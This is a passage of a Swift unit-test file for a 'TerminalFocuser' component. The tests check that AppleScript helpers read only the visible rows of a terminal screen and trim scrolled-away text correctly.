    /// all handed over. Seeing nothing at all would leave a row saying that
    /// its agent is at work while that one asks.
    @Test func aScreenThatCannotBeCutIsReadWhole() throws {
        let drawn = try #require(TerminalFocuser.screenScript.range(of: "on drawn("))
        let script = """
            on run argv
              return my drawn(item 1 of argv, item 2 of argv as integer, 80, 43200)
            end run

            \(TerminalFocuser.screenScript[drawn.lowerBound...])
            """
        for (text, rows, expected) in [
            ("old\na\nb", 2, "a\nb"), ("a\nb", 5, "a\nb"), ("old\na\u{2029}c\nb", 2, "old\na\u{2029}c\nb"), ("", 5, nil),
        ] as [(String, Int, String?)] {
            let said = try #require(TerminalFocuser.runScript(script, arguments: [text, "\(rows)"]))
            #expect(TerminalFocuser.screen(fromScript: said + "\n") == expected.map { .init(text: $0, columns: 80, lookedAt: 43200) }, "\(text)")
        }
    }

    /// Every reader takes the same screen, without what has scrolled away.
    @Test func everyScriptReadsOnlyTheScreen() throws {
        let scripts = [TerminalFocuser.screenScript, TerminalFocuser.numberedAnswerScript(number: 3),
                       try #require(TerminalFocuser.promptScript(keys: ["y"]))]
        for script in scripts {
            #expect(script.components(separatedBy: "text of s)").count - 1 == 1)
            #expect(script.contains("set lookedAt to my secondOfDay()\n") && script.contains("set rowCount to (rows of s)"))
            #expect(script.contains("on visibleText(allText, rowCount)"))
        }
    }
}
